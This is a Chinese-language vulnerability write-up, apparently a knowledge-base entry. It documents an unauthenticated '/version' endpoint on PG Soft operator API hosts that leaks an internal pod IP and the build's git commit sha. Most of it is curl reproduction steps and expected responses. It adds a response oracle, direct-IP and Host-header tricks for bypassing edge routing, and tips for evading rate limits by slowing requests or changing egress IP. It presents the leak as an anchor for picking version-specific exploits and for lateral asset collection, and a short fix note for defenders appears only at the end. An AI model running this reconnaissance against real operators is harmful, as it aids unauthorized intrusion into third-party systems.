# PG Soft operator-service-proxy /web-api/operator-proxy/{v1,v2}/version 免认证元数据泄露

## 结论

`GET|POST /web-api/operator-proxy/{v1,v2}/version`（Host: `public-api.<operator-domain>`）
被 APISIX/Envoy 路由到 `operator-service-proxy.backend-team.svc.cluster.local`，
该 handler **不受任何鉴权保护**：无 token / 无会话 / 无 Cookie，直接 200 `text/plain`，
正文为构建版本串：

```
10.1.0.2+224f2d6aa3da1ad6b52b4a0a766a842ac451867d
 └ 内网 Pod IP      └ 完整 git commit sha（40 位）
```

信息价值：
- 内网 Pod IP（`10.1.0.2`）→ 侧证 Kubernetes 扁平内网、辅助 SSRF/横向面定位；
- commit sha → 精确定位该运营代理服务的构建版本，可与该 commit 的历史 CVE/接口差异做比对，
  是同厂商同类目标做版本化 exploit 选择的关键锚点。

## 前置条件

- 目标为 PG Soft 运营商架构，`public-api.<operator-domain>` 的 443 可达（或能直连边缘 IP + Host 头）。
- 命中特征：响应头 `x-envoy-decorator-operation: operator-service-proxy.backend-team.svc.cluster.local:80/*`。
- 零账号 / 零 Cookie / 零 Token；GET、POST 皆可，无需任何 body 字段。
- 必须直连：`curl --noproxy '*'`（Python 用 `requests.Session(); s.trust_env = False`）。
- 建议 `--http1.1 --path-as-is`，避免本地代理/归一化改变路径。

## 复现

### 1) 一发定性

```bash
curl -sk --noproxy '*' --http1.1 -D - \
  'https://<PUBLIC_API_HOST>/web-api/operator-proxy/v1/version'
```

期望：

```http
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 49
x-envoy-decorator-operation: operator-service-proxy.backend-team.svc.cluster.local:80/*

10.1.0.2+224f2d6aa3da1ad6b52b4a0a766a842ac451867d
```

### 2) 双前缀 / 双方法确认（同一 handler）

```bash
# v2 + POST + 空体
curl -sk --noproxy '*' -D - -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' --data '' \
  'https://<PUBLIC_API_HOST>/web-api/operator-proxy/v2/version'

# 大小写不影响
curl -sk --noproxy '*' -D - \
  'https://<PUBLIC_API_HOST>/web-api/operator-proxy/v1/Version'
```

三次均 200 / 49B / 同一正文 → 与版本号、HTTP 方法、路径大小写无关。

### 3) 三态 oracle（关键：区分"真 handler"与"伪 200"）

```bash
# a) 前缀已注册但 handler 不存在
curl -sk --noproxy '*' -D - -o /dev/null \
  'https://<PUBLIC_API_HOST>/web-api/operator-proxy/v1/env'
# b) 目标 handler 存在
# c) 路由完全未注册（换 api.* 边缘主机打同一路径）
curl -sk --noproxy '*' -D - \
  'https://<API_HOST>/web-api/operator-proxy/v1/version'
```

| 响应 | 含义 |
|---|---|
| 404 / 0 字节 + `x-envoy-decorator-operation: operator-service-proxy...` | 前缀已注册、路由到该 upstream，但此 handler 不存在 |
| 200 / 49B `text/plain` + 同 envoy 头 | **目标 handler 存在，未鉴权读取成立** |
| 404 / 36 字节 `{"error_msg":"404 Route Not Found"}` | APISIX 未注册该路由（边缘主机不对） |

### 4) 绕过 DNS / 边缘域名

```bash
# 指定解析
curl -sk --noproxy '*' --resolve <PUBLIC_API_HOST>:443:<EDGE_IP> \
  'https://<PUBLIC_API_HOST>/web-api/operator-proxy/v1/version'

# 或直连 IP 带 Host
curl -sk --noproxy '*' -H 'Host: <PUBLIC_API_HOST>' \
  'https://<EDGE_IP>/web-api/operator-proxy/v1/version'
```

实测 HTTP/HTTPS、直连 IP 与域名两条路都返回同一 200/49B。

## 泄露面边界（同批实测，已穷举）

同前缀同 upstream 上以下 15 个语义名全部 404 / 0 字节 / 同 envoy 头：

```
env  config  health  healthz  metrics  info  build  status
swagger  openapi  docs  debug/pprof  debug/vars  health/live  health/ready
```

=> 该服务对外唯一额外元数据 handler 就是 `/version`，不要在其它语义名上继续耗时间。

同前缀另一可用未鉴权入口是 `Game/GetLaunchURLHTML`（返回白标会员站点/static 域/API base，
见知识库条目 1798）——两者互补：先用 `/version` 定位构建版本，再用 GetLaunchURLHTML 收集横向资产。

## 判据汇总

| 观察 | 结论 |
|---|---|
| 200 + `text/plain` + `<十段点分 IPv4>+<40hex>` | 未鉴权版本泄露成立 |
| 响应头含 `operator-service-proxy.backend-team.svc.cluster.local` | 确认上游是该运营代理服务 |
| 404 + 0B + 同 envoy 头 | 前缀已注册、handler 不存在（继续换语义名无意义） |
| 404 + 36B `404 Route Not Found` | 该边缘主机未注册此前缀 |
| POST 空体同样 200 | handler 不读 body、不校验任何凭据 |

## 失败常见原因

1. **拿到代理错误页 / 假 200**：漏了 `--noproxy '*'`（本类第一误报源）。
2. **404 + 36B Route Not Found**：打到了未注册该路由的边缘主机（例如 `api.*` 而不是 `public-api.*`）。
3. **404 + 0B + envoy 头**：路径拼错（多/少层级、版本号写错）。
4. **403 / 连接复位 / 挑战页**：边缘限速，降到 ≥3~5s/请求或换出口 IP。
5. **正文长度不是 49 字节**：说明命中的不是该构建（服务已升级），仍可按 `IP+sha` 格式判定成立并重新记录版本。

## 修复建议（给防守方）

把 `/version` 从匿名路由中摘除，或改返回只有服务名不含 Pod IP/commit 的健康检查串；
同时审计 APISIX 上该前缀下所有未加 auth 插件的精确路由。